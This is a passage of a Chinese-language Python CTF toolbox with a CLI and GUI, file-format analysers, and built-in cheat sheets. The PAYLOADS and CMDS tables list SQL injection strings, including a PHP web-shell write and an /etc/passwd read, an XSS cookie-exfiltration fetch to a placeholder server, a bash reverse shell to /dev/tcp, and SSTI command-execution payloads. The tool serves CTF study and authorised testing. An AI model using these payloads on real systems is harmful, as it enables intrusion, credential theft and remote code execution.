        if ctype == "IHDR" and length >= 8:
            w, h = struct.unpack(">II", data[pos + 8:pos + 16])
            extra = f" {w}×{h}"
        if ctype in ("tEXt", "iTXt", "zTXt"):
            extra = " " + data[pos + 8:pos + 8 + min(length, 120)].decode("utf-8", "replace")
        lines.append(f"  {ctype} 长度 {length}{extra}{note}")
        pos += 12 + length
        if ctype == "IEND":
            break
    if pos < len(data):
        lines.append(f"⚠ IEND 后附加 {len(data) - pos} 字节（常见藏文件/flag）: {flag_scan(data[pos:])}")
    return "\n".join(lines)


def jpeg_info(data):
    lines, pos = ["JPEG 段:"], 2
    while pos + 4 <= len(data):
        if data[pos] != 0xFF:
            break
        marker = data[pos + 1]
        if marker == 0xD9:
            lines.append("  EOI 结束")
            pos += 2
            break
        if marker == 0xDA:
            lines.append("  SOS 扫描数据开始")
            eoi = data.rfind(b"\xff\xd9")
            pos = eoi + 2 if eoi >= 0 else len(data)
            break
        length = struct.unpack(">H", data[pos + 2:pos + 4])[0]
        name = {0xE0: "APP0/JFIF", 0xE1: "APP1/EXIF", 0xDB: "DQT", 0xC0: "SOF0",
                0xC4: "DHT", 0xFE: "COM 注释"}.get(marker, f"FF{marker:02X}")
        extra = ""
        if marker == 0xFE:
            extra = " " + data[pos + 4:pos + 2 + length].decode("utf-8", "replace")
        lines.append(f"  {name} 长度 {length}{extra}")
        pos += 2 + length
    if pos < len(data):
        lines.append(f"⚠ EOI 后附加 {len(data) - pos} 字节: {flag_scan(data[pos:])}")
    return "\n".join(lines)


def zip_info(path):
    try:
        with zipfile.ZipFile(path) as z:
            lines = [f"ZIP 条目 {len(z.infolist())} 个，注释: {z.comment.decode('utf-8','replace') or '无'}"]
            for info in z.infolist():
                enc = " 🔒加密" if info.flag_bits & 0x1 else ""
                lines.append(f"  {info.filename} {info.file_size}→{info.compress_size} 字节{enc}")
            return "\n".join(lines)
    except Exception as e:
        return f"ZIP 解析失败: {e}（可能是伪加密/损坏，试 zip -FF 修复）"


def elf_info(data):
    cls = {1: "32位", 2: "64位"}.get(data[4], "?")
    endian = {1: "小端", 2: "大端"}.get(data[5], "?")
    fmt = "<" if data[5] == 1 else ">"
    machine = struct.unpack(fmt + "H", data[18:20])[0]
    machines = {3: "x86", 62: "x86-64", 40: "ARM", 183: "AArch64", 243: "RISC-V"}
    entry = struct.unpack(fmt + ("Q" if data[4] == 2 else "I"),
                          data[24:24 + (8 if data[4] == 2 else 4)])[0]
    hints = []
    if b"UPX!" in data:
        hints.append("UPX 壳特征（upx -d 脱壳）")
    for s in (b"ptrace", b"LD_PRELOAD", b"/proc/self", b"IsDebuggerPresent"):
        if s in data:
            hints.append(f"反调试特征 {s.decode()}")
    return (f"ELF {cls} {endian}，架构 {machines.get(machine, machine)}，入口 0x{entry:x}\n"
            f"提示: {'; '.join(hints) or '无明显壳/反调试特征'}；checksec 看 NX/PIE/Canary/RELRO")


def pe_info(data):
    try:
        pe_off = struct.unpack("<I", data[0x3C:0x40])[0]
        machine = struct.unpack("<H", data[pe_off + 4:pe_off + 6])[0]
        sections = struct.unpack("<H", data[pe_off + 6:pe_off + 8])[0]
        machines = {0x14c: "x86", 0x8664: "x86-64", 0xaa64: "ARM64"}
        return f"PE 架构 {machines.get(machine, hex(machine))}，节数 {sections}，PE 头偏移 0x{pe_off:x}"
    except Exception as e:
        return f"PE 解析失败: {e}"


def pcap_info(data):
    endian = "<" if data[:4] == b"\xd4\xc3\xb2\xa1" else ">"
    pos, packets = 24, 0
    ips, ports, protos = Counter(), Counter(), Counter()
    while pos + 16 <= len(data):
        _, _, caplen, _ = struct.unpack(endian + "IIII", data[pos:pos + 16])
        pkt = data[pos + 16:pos + 16 + caplen]
        packets += 1
        if len(pkt) > 14 and pkt[12:14] == b"\x08\x00" and len(pkt) > 34:
            ihl = (pkt[14] & 0x0F) * 4
            proto = pkt[14 + 9]
            protos[{6: "TCP", 17: "UDP", 1: "ICMP"}.get(proto, str(proto))] += 1
            ips[".".join(map(str, pkt[14 + 12:14 + 16]))] += 1
            ips[".".join(map(str, pkt[14 + 16:14 + 20]))] += 1
            if proto in (6, 17) and len(pkt) >= 14 + ihl + 4:
                ports[struct.unpack(">H", pkt[14 + ihl + 2:14 + ihl + 4])[0]] += 1
        pos += 16 + caplen
        if packets > 200_000:
            break
    fmt = lambda c: ", ".join(f"{k}×{v}" for k, v in c.most_common(10)) or "无"
    return (f"pcap 包数 {packets}\n协议: {fmt(protos)}\nIP: {fmt(ips)}\n"
            f"目的端口: {fmt(ports)}\nFlag: {flag_scan(data)}")


def checksum_file(path):
    data = open(path, "rb").read()
    return (f"大小 {len(data)}\nMD5 {hashlib.md5(data).hexdigest()}\n"
            f"SHA1 {hashlib.sha1(data).hexdigest()}\nSHA256 {hashlib.sha256(data).hexdigest()}\n"
            f"CRC32 {zlib.crc32(data) & 0xffffffff:08x}")


# ---------------------------------------------------------------- 速查数据
PAYLOADS = [
    ("SQLi", "万能登录", "' or 1=1-- -"), ("SQLi", "万能登录2", "admin'-- -"),
    ("SQLi", "联合列数", "' order by 3-- -"), ("SQLi", "联合查询", "' union select 1,2,3-- -"),
    ("SQLi", "查库名", "' union select 1,database(),3-- -"),
    ("SQLi", "查表名", "' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()-- -"),
    ("SQLi", "查列名", "' union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'-- -"),
    ("SQLi", "报错注入", "' and extractvalue(1,concat(0x7e,database()))-- -"),
    ("SQLi", "布尔盲注", "' and (select substr(database(),1,1)='a')-- -"),
    ("SQLi", "时间盲注", "' and if(1=1,sleep(5),0)-- -"),
    ("SQLi", "读文件", "' union select 1,load_file('/etc/passwd'),3-- -"),
    ("SQLi", "写 shell", "' union select 1,'<?php @eval($_POST[1]);?>',3 into outfile '/var/www/html/shell.php'-- -"),
    ("SQLi", "绕过空格", "'/**/union/**/select/**/1,2,3-- -"),
    ("SQLi", "绕过关键字", "' uniunionon seselectlect 1,2,3-- -"),
    ("XSS", "基础弹窗", "<script>alert(1)</script>"),
    ("XSS", "img onerror", "<img src=x onerror=alert(1)>"),
    ("XSS", "svg onload", "<svg onload=alert(1)>"),
    ("XSS", "属性逃逸", '\"><script>alert(1)</script>'),
    ("XSS", "javascript伪协议", "<a href=javascript:alert(1)>click</a>"),
    ("XSS", "大小写绕过", "<ScRiPt>alert(1)</ScRiPt>"),
    ("XSS", "cookie外带", "<script>fetch('http://你的服务器/?c='+document.cookie)</script>"),
]
PORTS = [(21, "FTP"), (22, "SSH"), (23, "Telnet"), (25, "SMTP"), (53, "DNS"),
         (80, "HTTP"), (110, "POP3"), (111, "RPC"), (135, "MSRPC"), (139, "NetBIOS"),
         (143, "IMAP"), (443, "HTTPS"), (445, "SMB"), (993, "IMAPS"), (995, "POP3S"),
         (1433, "MSSQL"), (1521, "Oracle"), (2049, "NFS"), (3306, "MySQL"), (3389, "RDP"),
         (5432, "PostgreSQL"), (5900, "VNC"), (5985, "WinRM"), (6379, "Redis"),
         (7001, "WebLogic"), (8000, "HTTP-alt"), (8080, "HTTP-proxy/Tomcat"),
         (8443, "HTTPS-alt"), (8888, "HTTP-alt"), (9000, "PHP-FPM"), (9200, "Elasticsearch"),
         (11211, "Memcached"), (27017, "MongoDB")]
CMDS = [
    ("nmap 全端口", "nmap -p- --min-rate 1000 -T4 目标"),
    ("nmap 服务版本", "nmap -sV -sC -p 端口 目标"),
    ("nmap UDP", "nmap -sU --top-ports 100 目标"),
    ("sqlmap 探测", 'sqlmap -u "URL?id=1" --batch'),
    ("sqlmap 脱库", 'sqlmap -u "URL?id=1" -D 库 -T 表 --dump'),
    ("hydra SSH", "hydra -l root -P 字典 ssh://目标"),
    ("john 破解", "john --wordlist=rockyou.txt hash.txt"),
    ("hashcat MD5", "hashcat -m 0 hash.txt rockyou.txt"),
    ("hashcat NTLM", "hashcat -m 1000 hash.txt rockyou.txt"),
    ("binwalk", "binwalk -e 文件"), ("foremost", "foremost -i 文件 -o out"),
    ("strings", "strings -n 6 文件 | grep -i flag"),
    ("exiftool", "exiftool 图片"), ("steghide 提取", "steghide extract -sf 图片"),
    ("zsteg", "zsteg -a 图片.png"),
    ("gobuster 目录", "gobuster dir -u URL -w 字典"),
    ("ffuf 目录", "ffuf -u URL/FUZZ -w 字典"),
    ("nc 监听", "nc -lvnp 4444"),
    ("反弹 shell", "bash -i >& /dev/tcp/你的IP/4444 0>&1"),
    ("python http", "python3 -m http.server 8000"),
    ("curl 看头", "curl -I URL"),
]


SSTI = [
    ("探测", "7*7 / ${7*7} / #{7*7} / {{7*7}} 看哪个被执行"),
    ("Jinja2", "{{config}} / {{self}} / {{''.__class__.__mro__[1].__subclasses__()}}"),
    ("Jinja2 过滤绕过", "{{request|attr('application')}} 点号被滤用 |attr / [] / request.args"),
    ("Twig", "{{_self.env.registerUndefinedFilterCallback('exec')}}"),
    ("Freemarker", "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}"),
    ("Velocity", "#set($e='exp')$e.getClass().forName('java.lang.Runtime')"),
    ("Smarty", "{php}phpinfo();{/php} / {system('id')}"),
    ("ERB", "<%= 7*7 %> / <%= `id` %>"),
    ("Mako", "${7*7} / <%import os%>${os.popen('id').read()}"),
    ("防御", "模板与用户输入分离、沙箱、禁用危险属性访问"),
]
SSRF = [
    ("内网探测", "http://127.0.0.1 / http://localhost / http://0.0.0.0"),
    ("IP 变形", "2130706433（十进制）/ 0x7f000001 / 0177.0.0.1（八进制）/ 127.1"),
    ("DNS 重绑定", "域名解析先公网后内网，绕过校验时序"),
    ("协议", "file:///etc/passwd / gopher:// / dict:// / ftp://（看服务端支持）"),
    ("云元数据", "169.254.169.254（云环境 IMDS，CTF 模拟题常见）"),
    ("重定向绕过", "302 跳转到内网地址，校验只查首跳时有效"),
    ("URL 解析差异", "http://expected@evil / http://evil#@expected / 反斜杠、@、# 混淆"),
    ("防御", "白名单域名、解析后校验 IP、禁用危险协议、响应不回显"),
]
UPLOAD = [
    ("后缀绕过", ".php5/.phtml/.phar / 大小写 .PHP / 双写 .pphphp"),
    ("Apache 解析", "shell.php.xxx（未知后缀向前解析）/ .htaccess 改解析"),
    ("Nginx 解析", "shell.jpg/.php 路径解析漏洞（旧版本配置）"),
    ("MIME 伪造", "Content-Type 改 image/png"),
    ("文件头伪造", "GIF89a 头 + 脚本内容，绕过 getimagesize"),
    ("00 截断", "shell.php%00.jpg（旧 PHP）"),
    ("条件竞争", "上传后删除前访问，配合包含"),
    ("防御", "白名单后缀+随机重命名、上传目录禁执行、内容校验"),
]
PWN = [
    ("checksec", "checksec --file=./pwn 看 NX/PIE/Canary/RELRO"),
    ("ROP 查找", "ROPgadget --binary ./pwn | grep 'pop rdi'"),
    ("one_gadget", "one_gadget libc.so.6 找 execve 一步到位地址"),
    ("libc 识别", "泄露 puts 地址后用 libc-database / 在线 libc search 定位版本"),
    ("格式化字符串", "%p 泄露栈、%n 写任意地址，先测偏移 %6$p"),
    ("栈溢出偏移", "cyclic 200 生成，崩溃后 cyclic -l 0x... 算偏移"),
    ("ret2libc", "pop rdi; ret + /bin/sh 地址 + system，栈对齐加 ret"),
    ("堆题工具", "pwndbg heap / bins / vis 查看 tcache/fastbin"),
    ("shellcode", "pwntools shellcraft.sh()，注意坏字符过滤"),
    ("pwntools 模板", "from pwn import *; context.arch='amd64'; io=process('./pwn')"),
    ("整数溢出", "有符号/无符号比较、长度截断、负数下标"),
    ("沙箱", "seccomp 禁 execve 时用 open/read/write ORW 读 flag"),
]
FORENSICS = [
    ("内存取证", "volatility3 -f mem.raw windows.pslist / filescan / dumpfiles"),
    ("流量分析", "Wireshark 追踪流、导出 HTTP 对象、tshark -r a.pcap -Y http"),
    ("磁盘镜像", "Autopsy / FTK Imager 挂载，查回收站、浏览器记录、注册表"),
    ("日志时间线", "按时间排序合并多日志，找异常 IP/账号/进程"),
    ("图片隐写", "steghide/zsteg/stegsolve、LSB、EXIF、附加数据、宽高 CRC"),
    ("音频隐写", "Audacity 频谱图、SSTV、DTMF、LSB"),
    ("压缩包", "伪加密改标志位、明文攻击、CRC 爆破小文件、注释藏信息"),
    ("文档", "docx/xlsx 本质 zip 解开看 xml、宏、修订记录"),
    ("浏览器", "History/Cookies/Login Data 是 SQLite，直接查表"),
    ("注册表", "NTUSER.DAT 查 Run 键、最近文档、USB 记录"),
]
WEB_EXTRA = [
    ("JWT", "alg=none / 弱密钥爆破 / kid 注入 / jku 伪造，jwt 命令解析"),
    ("反序列化", "PHP unserialize 魔术方法链 / Java ysoserial / Python pickle"),
    ("XXE", "外部实体读文件、盲 XXE 带外，防御禁用 DTD"),
    ("目录穿越", "../ 变形 ..%2f / ....// / 编码绕过"),
    ("命令注入", "; | && $() 反引号，空格用 ${IFS}，关键字拼接绕过"),
    ("文件包含", "php://filter 读源码 base64、data://、日志包含"),
    ("竞态", "优惠券/提现并发，Burp Turbo Intruder"),
    ("逻辑漏洞", "改价格/数量为负、跳步骤、水平越权改 id"),
]


def cheat(rows, query=""):
    q = query.lower()
    sel = [r for r in rows if q in " ".join(map(str, r)).lower()]
    return "\n".join("  ".join(map(str, r)) for r in sel) or "无匹配"


# ---------------------------------------------------------------- GUI
def run_gui():
    import tkinter as tk
    from tkinter import filedialog, messagebox, ttk

    root = tk.Tk()
    root.title("火柴 CTF 全能工具")
    root.geometry("860x620")
    style = ttk.Style(root)
    try:
        style.theme_use("clam")
    except tk.TclError:
        pass
    nb = ttk.Notebook(root)
    nb.pack(fill="both", expand=True, padx=8, pady=8)

    def tab(name):
        f = ttk.Frame(nb, padding=12)
        nb.add(f, text=name)
        return f

    def out_box(parent):
        t = tk.Text(parent, height=12, wrap="word", font=("Consolas", 10))
        t.pack(fill="both", expand=True, pady=6)
        return t

    def show(t, s):
        t.delete("1.0", "end")
        t.insert("1.0", s)

    def _safe(fn, arg):
        try:
            return fn(arg)
        except Exception as e:
            return f"错误：{e}"

    # 编解码
    f = tab("编解码")
    inp = tk.Text(f, height=4, font=("Consolas", 10)); inp.pack(fill="x")
    inp.insert("1.0", "ZmxhZ3t0ZXN0fQ==")
    row = ttk.Frame(f); row.pack(fill="x", pady=4)
    kind = ttk.Combobox(row, values=["b64", "b32", "b85", "hex", "url", "unicode", "html",
                                     "morse", "caesar", "rail", "vigenere", "rot13", "bin",
                                     "oct", "dec", "atbash", "xor", "bf", "rev"], state="readonly")
    kind.set("b64"); kind.pack(side="left")
    key = ttk.Entry(row, width=18); key.pack(side="left", padx=6)
    ttk.Label(row, text="密钥/移位/栏数").pack(side="left")
    out = out_box(f)
    def do_codec(decode):
        try:
            show(out, codec(kind.get(), inp.get("1.0", "end").strip(), decode, key.get().strip()))
        except Exception as e:
            messagebox.showerror("错误", str(e))
    ttk.Button(row, text="编码 →", command=lambda: do_codec(False)).pack(side="left", padx=4)
    ttk.Button(row, text="← 解码", command=lambda: do_codec(True)).pack(side="left")
    ttk.Button(row, text="凯撒爆破", command=lambda: show(
        out, "\n".join(f"移位 {i}: {caesar(inp.get('1.0','end').strip(), i)}" for i in range(1, 26)))
    ).pack(side="left", padx=4)

    # 哈希
    f = tab("哈希")
    hin = ttk.Entry(f); hin.pack(fill="x"); hin.insert(0, "5d41402abc4b2a76b9719d911017c592")
    hout = out_box(f)
    row = ttk.Frame(f); row.pack(fill="x")
    ttk.Button(row, text="识别", command=lambda: show(hout, hash_identify(hin.get()))).pack(side="left")
    ttk.Button(row, text="计算", command=lambda: show(hout, hash_calc(hin.get()))).pack(side="left", padx=4)
    ttk.Button(row, text="字典破解", command=lambda: show(
        hout, (lambda w: f"✅ 破解成功：{w}" if w else "❌ 内置字典未命中")(hash_crack(hin.get())))).pack(side="left")

    # RSA
    f = tab("RSA")
    entries = {}
    for label in ("p", "q", "e", "n", "m", "c"):
        r = ttk.Frame(f); r.pack(fill="x", pady=2)
        ttk.Label(r, text=label, width=4).pack(side="left")
        entries[label] = ttk.Entry(r); entries[label].pack(side="left", fill="x", expand=True)
    entries["e"].insert(0, "65537")
    rout = out_box(f)
    def do_rsa():
        try:
            v = {k: (int(e.get()) if e.get().strip() else None) for k, e in entries.items()}
            show(rout, rsa_compute(p=v["p"], q=v["q"], e=v["e"] or 65537, n=v["n"], m=v["m"], c=v["c"]))
        except Exception as e:
            messagebox.showerror("错误", str(e))
    def do_factor():
        try:
            n = int(entries["n"].get())
            r = rsa_factor(n)
            show(rout, f"n = {r[0]} × {r[1]}" if r else "试除未分解，大 n 用 factordb/yafu")
            if r:
                entries["p"].delete(0, "end"); entries["p"].insert(0, r[0])
                entries["q"].delete(0, "end"); entries["q"].insert(0, r[1])
        except Exception as e:
            messagebox.showerror("错误", str(e))
    row = ttk.Frame(f); row.pack(fill="x")
    ttk.Button(row, text="计算", command=do_rsa).pack(side="left")
    ttk.Button(row, text="分解 n", command=do_factor).pack(side="left", padx=4)
    def do_wiener():
        try:
            e = int(entries["e"].get() or 65537); n = int(entries["n"].get())
            c = int(entries["c"].get()) if entries["c"].get().strip() else None
            r = rsa_wiener(e, n, c)
            show(rout, f"Wiener 成功 d={r[0]}" + (f"\nm={r[1]}\n文本={int_to_text(r[1])}" if r[1] is not None else "")
                 if r else "Wiener 未成功（d 不够小）")
        except Exception as e:
            messagebox.showerror("错误", str(e))
    def do_adv_factor(fn, name):
        try:
            n = int(entries["n"].get()); r = fn(n)
            show(rout, f"{name}: n = {r[0]} × {r[1]}" if r else f"{name} 未分解")
        except Exception as e:
            messagebox.showerror("错误", str(e))
    ttk.Button(row, text="Wiener", command=do_wiener).pack(side="left", padx=4)
    ttk.Button(row, text="Fermat", command=lambda: do_adv_factor(rsa_fermat, "Fermat")).pack(side="left")
    ttk.Button(row, text="Pollard", command=lambda: do_adv_factor(rsa_pollard, "Pollard")).pack(side="left", padx=4)

    # 日志
    f = tab("日志分析")
    lin = tk.Text(f, height=8, font=("Consolas", 9)); lin.pack(fill="x")
    lout = out_box(f)
    ttk.Button(f, text="分析", command=lambda: show(lout, log_analyze(lin.get("1.0", "end")))).pack()

    # 隐写
    f = tab("图片隐写")
    sout = out_box(f)
    def pick(fn):
        path = filedialog.askopenfilename(filetypes=[("图片", "*.png *.jpg *.jpeg *.bmp *.gif"), ("全部", "*.*")])
        if path:
            try:
                show(sout, fn(path))
            except Exception as e:
                messagebox.showerror("错误", str(e))
    row = ttk.Frame(f); row.pack(fill="x")
    ttk.Button(row, text="LSB 提取", command=lambda: pick(lsb_extract)).pack(side="left")
    ttk.Button(row, text="strings", command=lambda: pick(img_strings)).pack(side="left", padx=4)

    # 智能识别 / 文本分析
    f = tab("智能分析")
    ain = tk.Text(f, height=5, font=("Consolas", 10)); ain.pack(fill="x")
    ain.insert("1.0", "Wm14aFozdDBaWE4wZlE9PQ==")
    aout = out_box(f)
    row = ttk.Frame(f); row.pack(fill="x")
    for label, fn in (("多层解码", auto_decode), ("Flag 扫描", flag_scan),
                      ("IOC 提取", ioc_extract), ("频率分析", freq_analyze),
                      ("JWT 解析", jwt_parse), ("Cookie 分析", cookie_analyze)):
        ttk.Button(row, text=label, command=lambda fn=fn: show(
            aout, _safe(fn, ain.get("1.0", "end").strip()))).pack(side="left", padx=2)

    # 文件分析
    f = tab("文件分析")
    fout = out_box(f)
    row = ttk.Frame(f); row.pack(fill="x")
    def pick_file(fn):
        path = filedialog.askopenfilename()
        if path:
            try:
                show(fout, fn(path))
            except Exception as e:
                messagebox.showerror("错误", str(e))
    ttk.Button(row, text="选文件分析", command=lambda: pick_file(file_info)).pack(side="left", padx=4)
    ttk.Button(row, text="校验和", command=lambda: pick_file(checksum_file)).pack(side="left")

    # 杂项计算
    f = tab("杂项")
    min_ = ttk.Entry(f); min_.pack(fill="x"); min_.insert(0, "192.168.1.0/24")
    mout = out_box(f)
    row = ttk.Frame(f); row.pack(fill="x")
    for label, fn in (("IP/CIDR", ip_calc), ("时间戳", timestamp_convert),
                      ("进制(10)", lambda v: radix_convert(v, 10)),
                      ("进制(16)", lambda v: radix_convert(v, 16))):
        ttk.Button(row, text=label, command=lambda fn=fn: show(
            mout, _safe(fn, min_.get().strip()))).pack(side="left", padx=2)

    # 速查
    for name, rows in (("Payload", PAYLOADS), ("SSTI", SSTI), ("SSRF", SSRF),
                       ("上传", UPLOAD), ("Pwn", PWN), ("取证", FORENSICS),
                       ("Web进阶", WEB_EXTRA), ("端口", PORTS), ("命令", CMDS)):
        f = tab(name)
        q = ttk.Entry(f); q.pack(fill="x")
        t = out_box(f)
        show(t, cheat(rows))
        q.bind("<KeyRelease>", lambda e, rows=rows, q=q, t=t: show(t, cheat(rows, q.get())))

    ttk.Label(root, text="仅供学习与授权安全测试 · 纯本地运行").pack(pady=4)
    root.mainloop()


# ---------------------------------------------------------------- CLI
def main(argv=None):
    ap = argparse.ArgumentParser(prog="ctf", description="火柴 CTF 全能工具（CLI+GUI）")
    ap.add_argument("--version", action="version", version=f"ctf-toolbox v{__version__}")
    sub = ap.add_subparsers(dest="cmd")

    p = sub.add_parser("codec", help="编码/解码")
    p.add_argument("kind", choices=["b64", "b32", "b85", "hex", "url", "unicode", "html",
                                    "morse", "caesar", "rail", "vigenere", "rot13", "bin",
                                    "oct", "dec", "atbash", "xor", "bf", "rev"])
    p.add_argument("text")
    p.add_argument("-d", "--decode", action="store_true")
    p.add_argument("-k", "--key", default="")
    p.add_argument("--brute", action="store_true", help="凯撒爆破 25 种移位")

    p = sub.add_parser("hash", help="哈希识别/计算/破解")
    p.add_argument("action", choices=["id", "calc", "crack"])
    p.add_argument("value")
    p.add_argument("-w", "--wordlist", help="字典文件（每行一个）")

    p = sub.add_parser("rsa", help="RSA 计算/分解/Wiener/共模/小指数")
    for a in ("--p", "--q", "--e", "--n", "--m", "--c", "--e2", "--c2"):
        p.add_argument(a, type=int)
    p.add_argument("--factor", type=int, help="试除分解 n")
    p.add_argument("--fermat", type=int, help="Fermat 分解（p,q 接近）")
    p.add_argument("--pollard", type=int, help="Pollard Rho 分解")
    p.add_argument("--wiener", action="store_true", help="Wiener 攻击（需 --e --n，可选 --c）")
    p.add_argument("--common", action="store_true", help="共模攻击（需 --n --e --c --e2 --c2）")
    p.add_argument("--small-e", action="store_true", help="小指数开根（需 --e --c）")

    p = sub.add_parser("log", help="日志/流量分析")
    p.add_argument("file", nargs="?", help="日志文件，缺省读 stdin")

    p = sub.add_parser("stego", help="图片隐写")
    p.add_argument("action", choices=["lsb", "strings"])
    p.add_argument("file")

    for name, help_ in (("payload", "SQL注入/XSS 速查"), ("ports", "端口速查"), ("cmd", "命令速查"),
                        ("ssti", "SSTI 速查"), ("ssrf", "SSRF 速查"), ("upload", "文件上传速查"),
                        ("pwn", "Pwn 速查"), ("forensics", "取证速查"), ("web", "Web 进阶速查")):
        p = sub.add_parser(name, help=help_)
        p.add_argument("query", nargs="?", default="")

    p = sub.add_parser("auto", help="多层编码自动剥")
    p.add_argument("text")
    p = sub.add_parser("flagscan", help="扫描文本/文件中的 flag")
    p.add_argument("target", help="文本或文件路径")
    p = sub.add_parser("fileinfo", help="文件头/熵/嵌入/PNG/ZIP/ELF/PE/pcap 分析")
    p.add_argument("file")
    p = sub.add_parser("checksum", help="文件校验和")
    p.add_argument("file")
    p = sub.add_parser("jwt", help="JWT 解析")
    p.add_argument("token")
    p = sub.add_parser("cookie", help="Cookie 分析")
    p.add_argument("header")
    p = sub.add_parser("ioc", help="IOC 提取（URL/邮箱/IP/哈希/flag）")
    p.add_argument("text")
    p = sub.add_parser("freq", help="字母频率/IC 分析")
    p.add_argument("text")
    p = sub.add_parser("radix", help="进制转换")
    p.add_argument("value"); p.add_argument("--from", dest="from_base", type=int, default=10)
    p = sub.add_parser("time", help="时间戳转换")
    p.add_argument("value")
    p = sub.add_parser("ip", help="IP/CIDR 计算")
    p.add_argument("cidr")
    p = sub.add_parser("crt", help="中国剩余定理，格式 余数,模数;余数,模数")
    p.add_argument("pairs")
    p = sub.add_parser("aes", help="AES ECB/CBC 加解密（纯 Python）")
    p.add_argument("action", choices=["enc", "dec"])
    p.add_argument("text", help="明文，或解密时 hex/base64 密文")
    p.add_argument("-k", "--key", required=True, help="密钥（字符串或 hex: 前缀）")
    p.add_argument("--iv", default="", help="IV（字符串或 hex: 前缀）")
    p.add_argument("--mode", choices=["ecb", "cbc"], default="cbc")
    p = sub.add_parser("rc4", help="RC4 加解密")
    p.add_argument("action", choices=["enc", "dec"])
    p.add_argument("text")
    p.add_argument("-k", "--key", required=True)

    sub.add_parser("gui", help="启动图形界面")
    args = ap.parse_args(argv)

    try:
        if args.cmd in (None, "gui"):
            run_gui()
        elif args.cmd == "codec":
            if args.brute:
                for i in range(1, 26):
                    print(f"移位 {i}: {caesar(args.text, i)}")
            else:
                print(codec(args.kind, args.text, args.decode, args.key))
        elif args.cmd == "hash":
            if args.action == "id":
                print(hash_identify(args.value))
            elif args.action == "calc":
                print(hash_calc(args.value))
            else:
                words = None
                if args.wordlist:
                    words = [l.strip() for l in open(args.wordlist, encoding="utf-8", errors="ignore") if l.strip()]
                w = hash_crack(args.value, words)
                print(f"✅ 破解成功：{w}" if w else "❌ 字典未命中")
        elif args.cmd == "rsa":
            if args.wiener:
                r = rsa_wiener(args.e, args.n, args.c)
                print(f"Wiener 成功 d={r[0]}" + (f"\nm={r[1]}\n文本={int_to_text(r[1])}" if r[1] is not None else "")
                      if r else "Wiener 未成功（d 不够小）")
            elif args.common:
                m = rsa_common_modulus(args.n, args.e, args.c, args.e2, args.c2)
                print(f"m = {m}\n文本 = {int_to_text(m)}")
            elif args.small_e:
                m = rsa_small_e(args.e or 3, args.c)
                print(f"m = {m}\n文本 = {int_to_text(m)}" if m is not None else "开根不整（m^e ≥ n，需广播攻击 Hastad）")
            elif args.factor or args.fermat or args.pollard:
                n = args.factor or args.fermat or args.pollard
                fn = rsa_factor if args.factor else rsa_fermat if args.fermat else rsa_pollard
                r = fn(n)
                print(f"n = {r[0]} × {r[1]}" if r else "未分解，试 factordb/yafu/其他方法")
            else:
                print(rsa_compute(p=args.p, q=args.q, e=args.e or 65537,
                                  n=args.n, m=args.m, c=args.c))
        elif args.cmd == "log":
            text = open(args.file, encoding="utf-8", errors="ignore").read() if args.file else sys.stdin.read()
            print(log_analyze(text))
        elif args.cmd == "stego":
            print(lsb_extract(args.file) if args.action == "lsb" else img_strings(args.file))
        elif args.cmd in ("payload", "ports", "cmd", "ssti", "ssrf", "upload", "pwn", "forensics", "web"):
            rows = {"payload": PAYLOADS, "ports": PORTS, "cmd": CMDS, "ssti": SSTI,
                    "ssrf": SSRF, "upload": UPLOAD, "pwn": PWN,
                    "forensics": FORENSICS, "web": WEB_EXTRA}[args.cmd]
            print(cheat(rows, args.query))
        elif args.cmd == "auto":
            print(auto_decode(args.text))
        elif args.cmd == "flagscan":
            if os.path.isfile(args.target):
                print(flag_scan(open(args.target, "rb").read()))
            else:
                print(flag_scan(args.target))
        elif args.cmd == "fileinfo":
            print(file_info(args.file))
        elif args.cmd == "checksum":
            print(checksum_file(args.file))
        elif args.cmd == "jwt":
            print(jwt_parse(args.token))
        elif args.cmd == "cookie":
            print(cookie_analyze(args.header))
        elif args.cmd == "ioc":
            print(ioc_extract(args.text))
        elif args.cmd == "freq":
            print(freq_analyze(args.text))
        elif args.cmd == "radix":
            print(radix_convert(args.value, args.from_base))
        elif args.cmd == "time":
            print(timestamp_convert(args.value))
        elif args.cmd == "ip":
            print(ip_calc(args.cidr))
        elif args.cmd == "crt":
            pairs = [tuple(map(int, p.split(","))) for p in args.pairs.split(";")]
            x, M = crt_solve(pairs)
            print(f"x ≡ {x} (mod {M})\n文本 = {int_to_text(x)}")
        elif args.cmd == "aes":
            key = bytes.fromhex(args.key[4:]) if args.key.startswith("hex:") else args.key.encode()
            iv = (bytes.fromhex(args.iv[4:]) if args.iv.startswith("hex:")
                  else args.iv.encode().ljust(16, b"\x00")[:16] if args.iv else b"\x00" * 16)
            if args.action == "enc":
                ct = aes_crypt(args.text.encode(), key, iv, args.mode)
                print(f"hex: {ct.hex()}\nbase64: {base64.b64encode(ct).decode()}")
            else:
                raw = (bytes.fromhex(args.text) if re.fullmatch(r"[0-9a-fA-F]+", args.text)
                       else base64.b64decode(args.text))
                print(aes_crypt(raw, key, iv, args.mode, decrypt=True).decode("utf-8", "replace"))
        elif args.cmd == "rc4":
            if args.action == "enc":
                print(rc4_crypt(args.text.encode(), args.key.encode()).hex())
            else:
                print(rc4_crypt(bytes.fromhex(args.text), args.key.encode()).decode("utf-8", "replace"))
    except (ValueError, binascii.Error, OSError) as e:
        print(f"错误：{e}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
